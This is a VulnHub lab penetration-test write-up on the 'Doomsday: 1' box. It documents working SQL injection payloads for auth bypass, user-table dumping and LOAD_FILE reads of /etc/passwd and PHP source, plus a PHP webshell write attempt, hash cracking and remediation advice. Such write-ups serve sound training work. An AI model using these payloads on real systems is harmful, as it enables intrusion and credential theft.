# Doomsday: 1 — Penetration Test Report

**Target:** Doomsday: 1 (VulnHub)
**Author (box creator):** c0rruptedb1t
**Lab source:** https://www.vulnhub.com/entry/doomsday-1,413/
**Tester:** Nur Anis Najwa Binti Kamarudin (52215125486)

**Status:** Submitted as a final report of work completed. An initial low-privilege foothold and the challenge flag(s) were not obtained within the available time; see Sections 8–9 and 12 for a full account of what was attempted and the reasoning behind where effort was spent.

---

## 1. Executive Summary

This is a two-VM VulnHub boot2root lab themed around the fictional "Stheno Corporation." The objective is to disable the corporation's doomsday devices and retrieve a flag served from `http://192.168.56.105/flag.php`. So far, external enumeration identified a custom PHP web application vulnerable to SQL injection on two separate parameters. This was used to bypass authentication, dump the full application user table (including password hashes), and crack one account's credentials. Authenticating as that account on the web application exposed a hidden, role-gated file download containing a password-protected archive, which is the current focus of ongoing work. Privilege escalation, flag retrieval, and investigation of two unusual network services remain outstanding.

- **Objective:** Disable the doomsday devices and retrieve the flag from `flag.php` on 192.168.56.105.
- **Result so far:** Full, repeatable SQL injection exploitation chain (auth bypass, UNION-based data extraction, arbitrary file read, confirmed-limited arbitrary file write) achieved and documented; one set of application credentials cracked; source code of the vulnerable application fully disclosed; network architecture between the two VMs mapped and explained. The intended low-privilege foothold (assessed to be gated behind the encrypted archive or `SthenoDevTool`) has not yet been reached; no flag has been retrieved.
- **Preliminary risk rating:** Critical (unauthenticated/remote SQL injection leading to full user-table disclosure, source code disclosure, and arbitrary file read)

---

## 2. Scope

| Item | Detail |
|---|---|
| In scope | 192.168.56.105 ("Doomsday Server"), 192.168.56.107 ("Control Server") — host-only network |
| Out of scope | Host machine, internet-facing systems |
| Rules of engagement | Lab exercise only; isolated host-only VirtualBox network |

---

## 3. Lab Environment Setup

- VirtualBox host-only adapter ("VirtualBox Host-Only Ethernet Adapter", distinct from a pre-existing `#2` adapter on `192.168.117.0/24` which is unrelated to this lab):
  - IPv4 Address: `192.168.56.1`
  - IPv4 Netmask: `255.255.255.0`
  - DHCP Server: `192.168.56.100`, range `192.168.56.101–192.168.56.254`
- Both Doomsday VMs and the attacker (Kali) VM attached to this host-only network and powered on simultaneously.
- Attacker VM obtained lease: `192.168.56.101`
- Target VMs confirmed up via ping sweep: `192.168.56.105`, `192.168.56.107`
- VM hostnames (observed at console only, not logged into): `HereBeICBMs` ("Doomsday Server", `.105`) and `stheno` ("Control Server", `.107`)
- Per the lab's own notes, `.107` is not expected to be directly reachable/interactive from the host; it responded to ICMP during the sweep but this has not yet been tested at the TCP/service level.

**[Screenshot: Host-only network adapter configuration (VirtualBox Host Network Manager)]**

**[Screenshot: Doomsday Server VM booted — hostname `HereBeICBMs` at login prompt]**

**[Screenshot: Control Server VM booted — hostname `stheno` at login prompt]**

---

## 4. Methodology

Standard external-first boot2root approach: host/service discovery → web enumeration → vulnerability identification and exploitation → credential harvesting and cracking → gated-content discovery → (pending) foothold and privilege escalation → flag capture.

---

## 5. Reconnaissance

### 5.1 Host Discovery
```
$ nmap -sn 192.168.56.0/24
Nmap scan report for 192.168.56.105 — Host is up
Nmap scan report for 192.168.56.107 — Host is up
```
(Other hosts on the network — `.100`, `.103`, `.104` — are unrelated infrastructure/leftover VMs, not part of this target scope.)

**[Screenshot: Kali attacker VM network config (`ip a`) + `nmap -sn` ping sweep results]**

### 5.2 Port & Service Scanning (192.168.56.105)
```
$ nmap -sC -sV -p- 192.168.56.105
```

| Port | State | Service | Version / Notes |
|---|---|---|---|
| 22/tcp | open | ssh | OpenSSH 7.9p1 Debian 10+deb10u1 |
| 80/tcp | open | http | Apache httpd 2.4.38 (Debian) |
| 110/tcp | open | pop3? | Not genuine POP3 — returns an identical `+OK POP3 server ready` / `-ERR` to every NSE probe type (HTTP, SSL, SMB, Kerberos, SIP, etc.), indicating a custom scripted stub rather than a real mail service |
| 30109/tcp | open | unknown | Same fake-banner behavior as port 110; nmap's fingerprint also returned the string `"Verison Out Of Date"` (note the typo), suspected to be an intentional author clue rather than scan noise |

Ports 110 and 30109 have not yet been analyzed in depth — flagged for follow-up, likely related to a custom tool found later in Section 7.

**[Screenshot: Full `nmap -sC -sV -p-` output showing open ports 22/80/110/30109]**

**[Screenshot: Manual `nc` session against port 110 showing fake POP3 banner behavior]**

---

## 6. Enumeration

### 6.1 Web Content Discovery (192.168.56.105)
```
$ gobuster dir -u http://192.168.56.105/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

| Path | Status | Notes |
|---|---|---|
| `/flag.php` | 200 (69 bytes) | Present but trivially small — appears gated behind authentication/authorization, not the real flag content |
| `/index.php` | 200 | |
| `/login/` | 301 → `/login/` | Custom "Stheno Corporation Login Portal" |
| `/phpmyadmin/` | 301 → `/phpmyadmin/` | Not yet assessed |
| `/resources/` | 301 → `/resources/` | Static assets (logo, font); further brute-forcing did not surface additional files at time of writing |
| `/javascript/` | 301 → `/javascript/` | Contains `/javascript/jquery/` |
| `/server-status` | 403 | mod_status blocked, as expected |
| `.htaccess`, `.htpasswd` variants | 403 | Blocked, as expected |

**[Screenshot: Gobuster directory enumeration results]**

### 6.2 Login Portal
`http://192.168.56.105/login/` presents a username/password form (POST to `index.php`). Invalid submissions return the custom message `Username/Password Does not exist`, implemented server-side rather than via a framework default — consistent with hand-rolled authentication logic.

**[Screenshot: "Stheno Corporation Login Portal" in browser, showing "Username/Password Does not exist" error]**

---

## 7. Exploitation

### 7.1 Vulnerability: SQL Injection — Authentication Bypass (`username` parameter)

- **Description:** The login form's `username` field is concatenated directly into a backend SQL query without sanitization, allowing authentication bypass via a classic tautology payload.
- **Request:**
  ```
  POST /login/index.php HTTP/1.1
  Content-Type: application/x-www-form-urlencoded

  username=admin' OR '1'='1&password=test
  ```
  ```
  curl -s -c cookies.txt -X POST http://192.168.56.105/login/index.php \
    -d "username=admin' OR '1'='1&password=test"
  ```
- **Result:** Authenticated session established (valid `PHPSESSID` cookie issued). The response changed from the generic login error to an authenticated panel reading **"Account Type: Administrator"**, with a new form field (`qUser`, action `Query Email`) — i.e. the payload matched the first row returned by the (now unconstrained) query, which happened to be an administrator-type account.
- **Impact:** Full authentication bypass without valid credentials.

**[Screenshot: curl request/response showing SQLi login bypass → "Account Type: Administrator" panel]**

### 7.2 Vulnerability: SQL Injection — "Query Email" Feature (`qUser` parameter)

- **Description:** Once authenticated (via 7.1), an additional feature intended to look up a user's email by username is also injectable, and was confirmed to be a single-column, UNION-exploitable injection point.
- **Confirmation:**
  ```
  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' OR '1'='1" --data "search=Query Email"
  # → returns every user's email address (boolean-true dump)

  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' OR '1'='2" --data "search=Query Email"
  # → "Error: There is no user with the username: nonexistent' OR '1'='2" (boolean-false, confirms injection)

  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' UNION SELECT 1-- -" --data "search=Query Email"
  # → succeeds, confirming the underlying query returns exactly one column
  ```

  **[Screenshot: Boolean-true test (`'1'='1`) returning full email list]**

  **[Screenshot: Boolean-false test (`'1'='2`) returning "no user found"]**

  **[Screenshot: UNION SELECT 1 test confirming single-column result]**

- **Database fingerprint:**
  ```
  database(): users
  version(): 10.3.18-MariaDB-0+deb10u1
  current_user(): admin@localhost
  ```

  **[Screenshot: `database()`/`version()`/`current_user()` fingerprint output]**

- **Table enumeration:** Single table in scope — `users` — with columns: `USER`, `CURRENT_CONNECTIONS`, `TOTAL_CONNECTIONS`, `username`, `password`, `accountType`, `email`.

  **[Screenshot: `information_schema.tables` and `information_schema.columns` enumeration output]**

- **Full data dump:**
  ```
  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' UNION SELECT GROUP_CONCAT(username,0x3a,password,0x3a,accountType,0x3a,email SEPARATOR 0x0a) FROM users-- -" \
    --data "search=Query Email"
  ```

  | username | password (MD5) | accountType | email |
  |---|---|---|---|
  | SOP | `342156c488b0c89d77cbaf1072a2d429` | **-1** | *(none)* |
  | ella | `7f910055eaaaaa1677adda066aa8feb1` | 2 | ella@stheno.org |
  | cory | `e89905cc9033d572a9be54a1cd5e46f2` | 2 | cory@stheno.org |
  | robert | `a125a6b2a71e23adc002ac7fbe1a1042` | 2 | robert@stheno.org |
  | jason | `b221dfc17a7f6fe3e9c12136e87b5ec5` | 2 | jason@stheno.org |
  | james | `1a3b9584d244c575b2001543b95735e0` | 2 | james@stheno.org |
  | christopher | `7608b29a768bbf4c9787341a9f6c19f6` | 2 | christopher@stheno.org |
  | admin | `bf1a7aeafa06d484cc8629c2b29681b5` | 1 | admin@stheno.org |

  `accountType` appears to encode role: `1` = Administrator, `2` = Software Engineer (confirmed in 7.4), `-1` = unknown/special (account `SOP`, no email — flagged for further investigation).

  **[Screenshot: Full `GROUP_CONCAT` dump of username/password/accountType/email]**

- **Impact:** Complete disclosure of the application's user table, including password hashes for all accounts, via an authenticated-but-unauthorized injection point.

### 7.3 Offline Hash Cracking

- Hashes identified as unsalted MD5 (32 hex chars).
- **Tooling:** hashcat failed in this VM due to missing OpenCL/GPU runtime (`CL_PLATFORM_NOT_FOUND_KHR`); John the Ripper used instead.
  ```
  john --format=raw-md5 hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
  john --show --format=raw-md5 hashes.txt
  ```
- **Result:** 1 of 8 hashes cracked against rockyou.txt on first pass:
  ```
  robert : dexter
  ```
  Remaining 7 hashes (including `admin`) not yet cracked; further attempts with rule-based mutation in progress.

  **[Screenshot: John the Ripper cracking session — `robert:dexter` result, `--show` output]**

### 7.4 Role-Gated Content Disclosure

- Using the cracked credential on the **web application itself** (not SSH — confirmed to be a separate credential store, see 7.5):
  ```
  curl -s -c cookies2.txt -X POST http://192.168.56.105/login/index.php \
    -d "username=robert&password=dexter"
  ```
- **Result:** Authenticated panel now reads **"Account Type: Software Engineer"**, confirming `accountType=2` maps to this role, and exposes a direct download link not visible to the Administrator-bypass session:
  ```
  http://192.168.56.105/login/A4YzJuxf6RxxNQF9/SthenoDev.zip
  ```

  **[Screenshot: Authenticated `robert` session response — "Account Type: Software Engineer" + download link/button]**

- **Retrieved and inspected:**
  ```
  curl -s -b cookies2.txt -o SthenoDev.zip http://192.168.56.105/login/A4YzJuxf6RxxNQF9/SthenoDev.zip
  7z l SthenoDev.zip
  ```
  Archive contains three files, all AES-encrypted (zip compression method 99) and password-protected:
  - `Project Atlas.pdf`
  - `STHENODEV.mp4`
  - `SthenoDevTool` (likely a binary — suspected to relate to the unidentified services on ports 110/30109)

  **[Screenshot: `7z l SthenoDev.zip` listing — AES encryption method 99, 3 files]**

  **[Screenshot: `zip2john` hash extraction + John cracking session in progress]**

  Password-cracking of this archive (via `zip2john` + John) is in progress at time of writing.

### 7.5 Negative Result — SSH

- Credential `robert:dexter` was tested against SSH (port 22) and failed (`Permission denied`). This confirms the web application's user store is independent from the host's OS-level accounts — a distinction worth noting for anyone replicating this chain, since the cracked web credential does not directly yield a system shell.

  **[Screenshot: `ssh robert@192.168.56.105` with `dexter` password → Permission denied]**

### 7.6 Source Code Disclosure via `LOAD_FILE`
 
- With the admin-bypass session re-established, `LOAD_FILE()` was used through the same `qUser` injection point to read arbitrary world-readable files from disk, since MariaDB's `@@secure_file_priv` was found to be empty (no restriction). The target file path was passed as a hex literal (e.g. `0x2f6574632f706173737764` for `/etc/passwd`) to avoid quoting issues through the URL-encoded POST body:
  ```
  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' UNION SELECT LOAD_FILE(0x2f6574632f706173737764)-- -" --data "search=Query Email"
  ```
  This returned the full contents of `/etc/passwd`, revealing two OS accounts with interactive shells beyond the system defaults:
  ```
  stheno:x:1000:1000:stheno,,,:/home/stheno:/bin/bash
  developer:x:1001:1001:Stheno Software Engineer,,,:/home/developer:/bin/bash
  ```
  **[Screenshot: `/etc/passwd` disclosure via LOAD_FILE]**
 
- The same technique was used to read the application's own PHP source:
  ```
  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' UNION SELECT LOAD_FILE('/var/www/html/login/index.php')-- -" --data "search=Query Email"
  ```
  This disclosed the complete authentication and "Query Email" logic, confirming the vulnerability mechanics already identified by black-box testing, and additionally revealed a hardcoded database credential:
  ```php
  $host = "localhost";
  $user = "admin";
  $pass = "WAhYfKJYe4xHk58MvRBhUGtcL2a5sq";
  $dbname = "users";
  ```
  The source also confirmed the `accountType` role mapping directly from code comments: `-1 = SOP`, `1 = Admin`, `2 = Developer`.
 
  **[Screenshot: full disclosed PHP source of /login/index.php]**
 
- The disclosed credential was tested against: the `SthenoDev.zip` archive password (failed), SSH for both `stheno` and `developer` OS accounts (failed, `Permission denied` for both), and manually against phpMyAdmin (not conclusively tested due to time constraints). Querying `mysql.user` for stored authentication strings for other MySQL accounts (`root`, `phpmyadmin`, `admin`) returned no crackable hash material, consistent with those accounts using the `unix_socket`/`auth_socket` authentication plugin rather than a password hash — a standard, reasonably secure Debian/MariaDB default.
 
  **[Screenshot: SSH attempts with disclosed DB credential against stheno and developer accounts]**
  **[Screenshot: mysql.user query showing no crackable hashes for root/phpmyadmin/admin]**

  ### 7.7 Discovery of SSRF-style Proxy Architecture to the Control Server
 
- Reading the root `index.php` and `flag.php` sources via the same `LOAD_FILE` technique revealed that **both pages are thin proxies to the Control Server (192.168.56.107)**, using PHP's `file()` function against a hardcoded, non-parameterized URL:
  ```php
  // index.php (homepage, countdown display)
  $url='http://192.168.56.107/countdown/count.txt';
  $rawTime=file($url);
  $ICBMTime=implode('',$rawTime);
  // ... value embedded into a hidden <input> field read by countdown.js
 
  // flag.php
  $url='http://192.168.56.107/flag/flag.html';
  $rawTime=file($url);
  $ICBMTime=implode('',$rawTime);
  echo $ICBMTime;
  ```
  This explains the "Sorry but you have failed the CTF as the Doomsday Device has gone off." message observed earlier (Section 6/9): it is not static content on `.105`, but is fetched live, on every request, from `.107`. It also explains why `flag.php` returned an empty 200 response during an active countdown window following a VM reboot — `.107`'s page content changes based on its own internal timer state.
- Because the URL in both scripts is a fixed string rather than built from user input, this is **not an exploitable SSRF** — the fetched destination cannot be redirected to another path or host via these two entry points. It does, however, conclusively confirm that `.105` has outbound HTTP access to `.107` on port 80, and that **all authoritative state (the countdown timer and the flag content) is held on the Control Server**, with `.105` acting only as a read-only, user-facing window onto it.
- A full port scan of `.107` from the attacker machine (`nmap -p- 192.168.56.107`, ~27 minutes) confirmed **all 65,535 ports filtered / no-response** — consistent with the lab's documented firewall rules. `.107` is reachable only from `.105`, not from the external attacker host. This means any further interaction with the Control Server, or the actual device-disable mechanism, must be performed from a foothold on `.105` itself.
 
  **[Screenshot: disclosed index.php source showing the countdown.js / count.txt proxy]**
  **[Screenshot: disclosed flag.php source showing the flag.html proxy]**
  **[Screenshot: full nmap -p- scan of 192.168.56.107 showing all ports filtered]**

  ### 7.8 Arbitrary File Write — Confirmed but Restricted
 
- With `@@secure_file_priv` empty, `INTO OUTFILE` was tested as a path to writing a PHP webshell into the web root. The payload `<?php system($_GET["cmd"]);?>` was passed as the hex literal `0x3c3f7068702073797374656d28245f4745545b22636d64225d293b3f3e`:
  ```
  curl -s -b cookies.txt -X POST http://192.168.56.105/login/index.php \
    --data-urlencode "qUser=nonexistent' UNION SELECT 0x3c3f7068702073797374656d28245f4745545b22636d64225d293b3f3e INTO OUTFILE '/var/www/html/shell.php'-- -" --data "search=Query Email"
  ```
  This did not produce a reachable file (`curl http://192.168.56.105/shell.php?cmd=id` → 404), indicating the `mysql` OS-level process lacks write permission to `/var/www/html` (owned by `www-data`) — a sensible permissions boundary.
- A control test confirmed the write mechanism itself works correctly when targeting a location MySQL can write to:
  ```
  ... INTO OUTFILE '/tmp/sqltest.txt'-- -
  ```
  followed by a successful read-back via `LOAD_FILE('/tmp/sqltest.txt')`, confirming the written content matched exactly.
- A further attempt to write into `/home/developer/` (testing for a world-writable home directory, which would have enabled dropping an `authorized_keys` file for SSH access) also failed to produce a readable file, closing off that avenue as well.
- **Conclusion:** arbitrary file write is confirmed but is constrained to locations writable by the `mysql` system account (e.g. `/tmp`), which does not include the web root, user home directories, or (separately confirmed) root/adm-owned log directories such as `/var/log/apache2/`. This is a meaningful, correctly-configured boundary on an otherwise heavily exploitable application.
 
  **[Screenshot: failed webshell write and 404 confirmation]**
  **[Screenshot: successful /tmp write/read-back control test]**
  **[Screenshot: failed /home/developer/ write test]**

### 7.9 Ruled-Out Avenues (for completeness)
 
The following were investigated and found not to be productive, recorded here to avoid duplicate effort and to demonstrate enumeration thoroughness:
 
| Avenue | Result |
|---|---|
| Zip password via rockyou.txt (plain) | 0/8 cracked |
| Zip password via rockyou.txt + `best64` / `single` / `Jumbo` rule sets | Computationally infeasible on available hardware (no GPU/OpenCL; multi-year ETAs for exhaustive rule sets) |
| Zip password via custom theming/lore-based wordlists (Stheno, Medusa, Doomsday, ICBM, account names, "Account Type" strings from `countdown.js`, etc.) | 0 hits across several iterations |
| Zip password = disclosed MariaDB credential | Failed |
| Zip password = secret download-path token (`A4YzJuxf6RxxNQF9`) | Failed |
| Zip file comment metadata | Empty on all three archived files |
| Steganography / hidden strings in static assets (`logoWhite.png`, `USER-M.ttf`, `FONT.otf`, `LED.ttf`, `earth.jpg`) | All confirmed to be unmodified stock assets (GIMP export, standard licensed fonts, Apple-profile stock photo); no hidden data found |
| `SOP` account (accountType `-1`) authenticated via SQLi bypass | Grants identical panel/content to the `developer` role (same zip download link); no additional disclosure |
| Additional MySQL schemas (`mysql`, `phpmyadmin`, `performance_schema`) | Default/system schemas only; no custom data found |
| `/resources/` and `/javascript/` directories, deeper gobuster pass | No additional files found beyond those already identified |
| Apache access/error logs via `LOAD_FILE` | Unreadable — root/adm-owned, not world-readable |
| Manual interaction with ports 110 and 30109 (raw `nc`, POP3-style commands, plaintext "disable" commands) | Both ports return an identical static banner (`+OK POP3 server ready` / on later checks, directly `Verison Out Of Date`) regardless of input; no command parsing observed. Assessed to require a purpose-built client, most plausibly `SthenoDevTool` from the locked archive. |
| phpMyAdmin (`/phpmyadmin/`) | Confirmed live and reachable; not yet fully tested with disclosed credentials due to time constraints — flagged for follow-up |

### 7.10 Operational Note — Apache Unresponsiveness
 
During testing, port 80 on 192.168.56.105 became unresponsive (TCP connection accepted, but no HTTP response within a 10-second timeout) after an extended period of heavy automated requests (repeated gobuster scans, large `LOAD_FILE` reads, many sequential curl/SQLi probes) across several hours of continuous VM uptime. ICMP and other ports remained responsive throughout. A full VM power-cycle restored normal HTTP responsiveness. This is noted for the report as an operational observation — it may reflect resource constraints on the lab VM (2048MB RAM) under sustained automated load rather than a deliberate anti-automation control, but was not root-caused further given time constraints.

---

## 8. Privilege Escalation
*Pending — not yet reached.The intended low-privilege foothold is assessed to be gated behind the `SthenoDev.zip` archive (specifically the `SthenoDevTool` binary) or an as-yet-undiscovered mechanism for interacting with the services on ports 110/30109. No code execution or shell access on 192.168.56.105 has been achieved. The VulnHub listing states there is "one intended way to get low privilege user and two intended ways to get root" — neither has been reached at time of writing.*

## 9. Post-Exploitation / Objective Completion
*Pending. `flag.php` was observed to return a static failure message ("Sorry but you have failed the CTF as the Doomsday Device has gone off.") consistently in early testing, and later, following a VM reboot, to return an empty 200 response for an extended period — consistent with the countdown being mid-flight rather than expired. Per the official challenge description, the window is approximately 12 hours from boot. Source code review (Section 7.7) confirms this content is proxied live from the Control Server (192.168.56.107) and is not static content on the Doomsday Server. Two flags are expected per the official challenge description (one in a "secret folder," one root-only); neither has been located.*

## 10. Timeline

| Date | Activity |
|---|---|
| 2026-12-20 | Network/VM setup, host discovery, full port scan of `.105` |
| 2026-12-20 | Web enumeration (gobuster), login portal identified |
| 2026-12-20 | SQL injection discovered and confirmed on `username` (auth bypass) and `qUser` (Query Email) parameters |
| 2026-12-20 | Full `users` table dumped; hash cracking begun; `robert:dexter` cracked |
| 2026-12-20 | Authenticated as `robert` on web app; discovered and downloaded `SthenoDev.zip` |
| 2026-12-21 – 22 | Attempting to crack `SthenoDev.zip` password; `admin` and remaining hashes still being attempted |
| 2026-12-23 | Confirmed `flag.php` returns a static "Doomsday Device has gone off" failure message; investigated `countdown.js` and the homepage's hidden timer mechanism |
| 2026-12-23 | Full VM reboot performed to test countdown reset behavior; confirmed `flag.php` returns an empty response during an active (non-expired) countdown window |
| 2026-12-23 | Used `LOAD_FILE` to disclose `/etc/passwd` (revealing `stheno` and `developer` OS accounts) and the full PHP source of `/login/index.php` and `/index.php`, uncovering a hardcoded MariaDB credential and the SSRF-style proxy architecture to the Control Server (192.168.56.107) |
| 2026-12-23 | Confirmed `INTO OUTFILE` write capability, restricted to locations writable by the `mysql` OS account (e.g. `/tmp`); webshell drop to the web root and writes to `/home/developer/` both failed due to permissions |
| 2026-12-23 | Full 65,535-port scan of 192.168.56.107 confirmed all ports filtered from the external attacker host, consistent with documented lab firewall rules |
| 2026-12-23 | Extensive additional password-cracking attempts against `SthenoDev.zip` (thematic wordlists, disclosed DB credential, download-path token) all unsuccessful; GPU-accelerated cracking (hashcat) unavailable in this environment (no OpenCL runtime, no internet access to install one) |
| 2026-12-23 | Confirmed official VulnHub challenge description: 12-hour countdown window, one intended low-privilege path, two intended root paths, two flags (one in a "secret folder," one root-only) |


## 11. Remediation Recommendations (preliminary)

| Finding | Risk | Recommendation |
|---|---|---|
| SQL injection — `username` field, login bypass | Critical | Use parameterized queries/prepared statements for all authentication logic; never concatenate user input into SQL |
| SQL injection — `qUser` field, "Query Email" feature | Critical | Same as above; apply least-privilege so even an authenticated low-role session cannot read arbitrary table data via injection |
| Unsalted MD5 password storage | High | Use a modern salted hashing algorithm (bcrypt/argon2) |
| Role-gated resource reachable via direct link once URL is known | Medium | Enforce server-side authorization checks on the resource itself, not just on navigation/UI visibility |
| Unidentified custom services on 110/30109 mimicking POP3 | Unknown (pending analysis) | To be assessed once `SthenoDevTool` is extracted and examined |
| Hardcoded database credential in PHP source | High | Use environment variables or a secrets manager rather than committing credentials to application source |
| `LOAD_FILE()` / `FILE` privilege granted to the web application's database account | High | The account used by the web application should not hold the `FILE` privilege; this allowed arbitrary read of any world-readable file on the host and would have allowed arbitrary write had web-root permissions been weaker |
| `@@secure_file_priv` left unrestricted | Medium | Restrict `secure_file_priv` to a specific, non-sensitive directory to limit the blast radius of SQL injection even when `FILE` privilege is unavoidable |


## 12. Lessons Learned
*To be completed at end of engagement. Noted so far: this box's attack surface is unusually deep for a single SQL injection point — the same vulnerability yielded authentication bypass, full data exfiltration, source code disclosure, and partial file-write capability, which is a good illustration of why SQL injection is rated Critical rather than scoped narrowly to "login bypass." Significant time in this engagement went into password-guessing against the encrypted archive once the architecture became clear that the Control Server, not further SQLi, holds the actual objective state; in hindsight, prioritizing the archive/binary analysis or deeper investigation of ports 110/30109 earlier may have been more time-efficient than extended wordlist and rule-based cracking attempts.*

## 13. References

- VulnHub entry: https://www.vulnhub.com/entry/doomsday-1,413/
- Tools used: nmap, gobuster, curl, John the Ripper, 7-Zip, exiftool, zip2john
  
